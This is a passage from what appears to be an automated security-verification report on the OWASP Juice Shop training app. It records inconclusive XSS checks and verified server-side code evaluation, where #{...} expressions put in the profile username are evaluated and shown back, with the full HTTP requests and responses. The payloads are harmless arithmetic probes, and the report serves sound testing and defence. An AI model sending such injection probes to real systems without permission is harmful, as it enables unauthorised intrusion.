opened in the browser: /#/search?q=vrf9c3b72a8
XSS payload ran in the browser: no
Compared with the normal request in step 10: same status 200, the identical answer.
```

The page's first request below; the part after # stays in the browser.

```http
GET / HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8

[page source omitted: the browser observation above decides the XSS test; full record in HAR]
```

**Attack · step 9** (carries the XSS payload) · `GET /#/search?q=vrf9c3b72a8` as account-1 → 200, 9984 bytes, marker not executed, 41 requests

```text
opened in the browser: /#/search?q=vrf9c3b72a8
XSS payload ran in the browser: no
Compared with the normal request in step 10: same status 200, the identical answer.
```

The page's first request below; the part after # stays in the browser.

```http
GET / HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8

[page source omitted: the browser observation above decides the XSS test; full record in HAR]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066)
```

</details>

Cross-run key `frontend/src/app/search-result/search-result.component.ts|CWE-79` · files: `evidence/T-034-poc.har`, `evidence/T-034-stored-xss-http-1.png` · [test details](#details-t-034)

<a id="t-144"></a>
#### 🟨 T-144 · Unsanitized server HTML rendered in data export — data-export.component.ts:58

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟢 Low, unchanged | CWE-79 · XSS | clear | 2026-12-24 11:16 UTC | [F-144](../assessment/appsec-assessment-juice-shop-standard.html#t-144) |

**Why not confirmed:** Agent's assessment: Source review confirms the sink (document.write of review.message/author echoed into exported userData, data-export.component.ts:58/72) and that review.message/author are stored unsanitized via POST /rest/products/:id/reviews (routes/creat….

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Source review confirms the sink (document.write of review.message/author echoed into exported userData, data-export.component.ts:58/72) and that review.message/author are stored unsanitized via POST /rest/products/:id/r….

Cross-run key `frontend/src/app/data-export/data-export.component.ts|CWE-79` · [test details](#details-t-144)

### Code injection

<a id="t-055"></a>
#### 🟥 T-055 · Code evaluation of stored username on profile page — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🔴 Critical → 🔴 Critical** | CWE-94 · injection | not-reviewed | 2026-12-24 11:17 UTC | [F-055](../assessment/appsec-assessment-juice-shop-standard.html#t-055) |

**What the test showed:** Code injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 40, 50: 302; baseline input, read with /profile, steps 41, 51: 200; true condition, steps 42, 46, 52, 56: 302, the same answer; true condition, read with /profile, steps 43, 47, 53, 57: its result returned; false condition, steps 44, 48, 54, 58: 302, the same answer; false condition, read with /profile, steps 45, 49, 55, 59: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 5 | `POST /profile` | account-1 | 302, 30 bytes |
| 6 | `GET /profile` | account-1 | 200, 5116 bytes |
| 7 | `POST /profile` | account-1 | 302, 30 bytes |
| 8 | `GET /profile` | account-1 | 200, 5114 bytes |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5116 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5114 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5119 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 200, 5117 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| 18 | `GET /profile` | account-1 | 500, 1044 bytes |
| 19 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-055-2da66a8a77bc70c2-code-evaluation-of-stored-username-on-profile-page-http-1.png](evidence/T-055-2da66a8a77bc70c2-code-evaluation-of-stored-username-on-profile-page-http-1.png)

![Evidence image evidence/T-055-2da66a8a77bc70c2-code-evaluation-of-stored-username-on-profile-page-http-2.png](evidence/T-055-2da66a8a77bc70c2-code-evaluation-of-stored-username-on-profile-page-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-055-2da66a8a77bc70c2-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 50, 51, 52, 53, 54, 55, 56, 57, 58, 59.

```text
Test agent's account: Attacker (account-1) sets their username to #{'vrfb381fc6a'+(8631*1028)} via POST /profile, then GET /profile returns the page with text 'vrfb381fc6a8872668', proving the server evaluated the embedded expression (8631*1028=8872668) with eval() and rendered the result, confirming server-side code evaluation via the stored username field.
```

**Normal request · step 40** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline: set username to plain marker
```

```http
POST /profile HTTP/1.1

{"username":"vrfb381fc6a"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 41** · `GET /profile` as account-1 → 200, 5112 bytes

```text
Test agent: Baseline profile read shows no computed value
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title>
```

**Attack · step 42** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{'vrfb381fc6a'+(8631*1028)}
```

```http
POST /profile HTTP/1.1

{"username":"#{'vrfb381fc6a'+(8631*1028)}"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 43** · `GET /profile` as account-1 → 200, 5135 bytes

```text
Test agent: Profile page shows evaluated product 8872668 appended to marker
Verifier's observation: its result returned
⟦vrfb381fc6a8872668⟧: server-computed product of injected expression appended to marker
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦vrfb381fc6a8872668⟧</p>
```

**Control · step 44** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to false-predicate expression #{'vrfb381fc6a'+(8631+1028)}
```

```http
POST /profile HTTP/1.1

{"username":"#{'vrfb381fc6a'+(8631+1028)}"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 45** · `GET /profile` as account-1 → 200, 5132 bytes

```text
Test agent: Profile page shows evaluated sum 9659, distinct class from true case
Verifier's observation: its result returned
⟦vrfb381fc6a9659⟧: server-computed sum of false-predicate expression
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦vrfb381fc6a9659⟧</p>
```

**Control · step 46** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second true-pair expression #{'vrfb381fc6a'+(8631*1029)}
```

```http
POST /profile HTTP/1.1

{"username":"#{'vrfb381fc6a'+(8631*1029)}"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 47** · `GET /profile` as account-1 → 200, 5135 bytes

```text
Test agent: Profile shows new product 8881299, matching second true value
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfb381fc6a8881299</p>
```

**Control · step 48** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second false-pair expression #{'vrfb381fc6a'+(8631+1029)}
```

```http
POST /profile HTTP/1.1

{"username":"#{'vrfb381fc6a'+(8631+1029)}"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 49** · `GET /profile` as account-1 → 200, 5132 bytes

```text
Test agent: Profile shows new sum 9660, matching second false value
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfb381fc6a9660</p>
```

**Normal request · step 50** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrfb381fc6a⟧"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 51** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5112 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 52** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 40: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrfb381fc6a'⟦+(8631*1028)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 53** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5135 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 41: same status 200; the answer differs (5112 → 5135 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]t: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfb381fc6a⟦8872668⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" m
[…] excerpt; full record in HAR
```

**Attack · step 54** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 40: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrfb381fc6a'⟦+(8631+1028)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 55** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 41: same status 200; the answer differs (5112 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]t: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfb381fc6a⟦9659⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 56** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 40: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrfb381fc6a'⟦+(8631*1029)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 57** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5135 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 41: same status 200; the answer differs (5112 → 5135 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]t: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfb381fc6a⟦8881299⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" m
[…] excerpt; full record in HAR
```

**Attack · step 58** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 40: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrfb381fc6a'⟦+(8631+1029)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 59** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 41: same status 200; the answer differs (5112 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]t: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfb381fc6a⟦9660⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5112 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5135 B · 200, 5132 B

the agent said: "Stored username of form #{expr} is eval()'d server-side and substituted into rendered profile page, proving code evaluation (CWE-94)."
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-055-2da66a8a77bc70c2-exchanges.json`, `evidence/T-055-2da66a8a77bc70c2-poc.har`, `evidence/T-055-2da66a8a77bc70c2-code-evaluation-of-stored-username-on-profile-page-http-1…`, `evidence/T-055-2da66a8a77bc70c2-code-evaluation-of-stored-username-on-profile-page-http-2…` · [test details](#details-t-055)

<a id="t-056"></a>
#### 🟥 T-056 · Code injection — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report | Evidence review |
| --- | --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-95 · injection | not-reviewed | 2026-12-24 11:18 UTC | [F-056](../assessment/appsec-assessment-juice-shop-standard.html#t-056) | 1 open evidence issue |

**What the test showed:** Eval injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 40, 50: 302; baseline input, read with /profile, steps 41, 51: 200; true condition, steps 42, 46, 52, 56: 302, the same answer; true condition, read with /profile, steps 43, 47, 53, 57: its result returned; false condition, steps 44, 48, 54, 58: 302, the same answer; false condition, read with /profile, steps 45, 49, 55, 59: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `POST /profile` | account-1 | 302, 30 bytes |
| 5 | `GET /profile` | account-1 | 200, 5128 bytes |
| 6 | `POST /profile` | account-1 | 302, 30 bytes |
| 7 | `GET /profile` | account-1 | 200, 5126 bytes |
| 8 | `POST /profile` | account-1 | 302, 30 bytes |
| 9 | `GET /profile` | account-1 | 200, 5128 bytes |
| 10 | `POST /profile` | account-1 | 302, 30 bytes |
| 11 | `GET /profile` | account-1 | 200, 5126 bytes |
| 12 | `POST /profile` | account-1 | 302, 30 bytes |
| 13 | `GET /profile` | account-1 | 200, 5131 bytes |
| 14 | `POST /profile` | account-1 | 302, 30 bytes |
| 15 | `GET /profile` | account-1 | 200, 5129 bytes |
| 16 | `POST /profile` | account-1 | 302, 30 bytes |
| 17 | `GET /profile` | account-1 | 500, 1044 bytes |
| 18 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-056-97cc03e43477ab0f-code-injection-http-1.png](evidence/T-056-97cc03e43477ab0f-code-injection-http-1.png)

![Evidence image evidence/T-056-97cc03e43477ab0f-code-injection-http-4.png](evidence/T-056-97cc03e43477ab0f-code-injection-http-4.png)

![Evidence image evidence/T-056-97cc03e43477ab0f-code-injection-explanation-2.png](evidence/T-056-97cc03e43477ab0f-code-injection-explanation-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-056-97cc03e43477ab0f-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out mark 1, which is not in the URL-decoded request of step 42. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 46, 47, 48, 49, 50, 51, 54, 55, 56, 57, 58, 59.

```text
Test agent's account: Attacker submits a username containing a #{expr} template expression via POST /profile; the server evaluates the expression server-side and the GET /profile page renders the computed numeric result in place of the username, proving code evaluation injection at the eval sink.
```

**Normal request · step 40** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline: plain-string username set
```

```http
POST /profile HTTP/1.1

email=vrf9d7f5c26@example.com&username=vrf9d7f5c26-plain

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 41** · `GET /profile` as account-1 → 200, 5124 bytes

```text
Test agent: Baseline profile read, no injected expression
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**Attack · step 42** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Username set to #{8596*4056} (true-class expression)
```

```http
POST /profile HTTP/1.1

email=vrf9d7f5c26@example.com&username=#{ 8596*4056 }

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 43** · `GET /profile` as account-1 → 200, 5111 bytes

```text
Test agent: Profile read renders evaluated product in page body
Verifier's observation: its result returned
⟦34865376⟧: Server-evaluated product rendered
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦34865376⟧</p>
```

**Control · step 44** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Username set to #{8596+4056} (false-class expression)
```

```http
POST /profile HTTP/1.1

email=vrf9d7f5c26@example.com&username=#{ 8596+4056 }

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 45** · `GET /profile` as account-1 → 200, 5108 bytes

```text
Test agent: Profile read renders a different evaluated sum
Verifier's observation: its result returned
⟦12652⟧: Different expression, different number
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦12652⟧</p>
```

**Attack · step 52** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Repeat of true-class expression for reproducibility
```

```http
POST /profile HTTP/1.1

email=vrf9d7f5c26@example.com&username=#{ 8596*4056 }

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 53** · `GET /profile` as account-1 → 200, 5111 bytes

```text
Test agent: Repeat read again renders 34865376, matching step 43
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">34865376</p>
```

**Normal request · step 50** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: email=vrf9d7f5c26@example.com
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf9d7f5c26%40example.com⟧&username=⟦vrf9d7f5c26-plain⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 51** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5124 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 46** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{+8596*4057+}
input, decoded: email=vrf9d7f5c26@example.com
Compared with the normal request in step 40: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf9d7f5c26%40example.com⟧&username=⟦%23%7B+8596%2A4057+%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 47** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5111 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 41: same status 200; the answer differs (5124 → 5111 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦34873972⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 48** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{+8596+4057+}
input, decoded: email=vrf9d7f5c26@example.com
Compared with the normal request in step 40: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf9d7f5c26%40example.com⟧&username=⟦%23%7B+8596%2B4057+%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 49** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5108 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 41: same status 200; the answer differs (5124 → 5108 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦12653⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**Attack · step 54** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{+8596+4056+}
input, decoded: email=vrf9d7f5c26@example.com
Compared with the normal request in step 40: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf9d7f5c26%40example.com⟧&username=⟦%23%7B+8596%2B4056+%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

